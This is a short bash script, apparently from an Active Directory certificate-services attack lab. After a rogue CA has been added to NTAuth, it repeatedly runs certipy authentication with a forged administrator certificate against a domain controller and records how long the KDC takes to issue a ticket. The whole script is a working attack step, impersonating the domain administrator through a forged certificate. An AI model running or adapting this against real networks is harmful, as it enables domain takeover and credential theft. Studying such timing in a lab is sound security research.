#!/usr/bin/env bash
# esc5a-auth-probe.sh - after the rogue CA is in NTAuth, measure when the KDC
# starts trusting it. No replication command, no service restart.
set -u
export PATH=$HOME/.local/bin:$PATH
cd /tmp/esc5a || exit 1
DC=10.0.0.10
ts() { date '+%H:%M:%S'; }
T0=$(date +%s)
for i in $(seq 1 15); do
    OUT=$(certipy auth -pfx administrator_forged.pfx -dc-ip $DC -ns $DC 2>&1)
    E=$(( $(date +%s) - T0 ))
    echo "--- attempt $i at $(ts) (+${E}s) ---"
    printf '%s\n' "$OUT" | grep -E 'Got TGT|Got hash|KDC_ERROR|\[-\]|\[+\]' | head -5
    if printf '%s' "$OUT" | grep -q 'Got TGT'; then
        echo "PROPAGATION_RESULT: trusted after ${E}s, no restart, no replication command"
        exit 0
    fi
    sleep 20
done
echo "PROPAGATION_RESULT: not trusted after $(( $(date +%s) - T0 ))s"
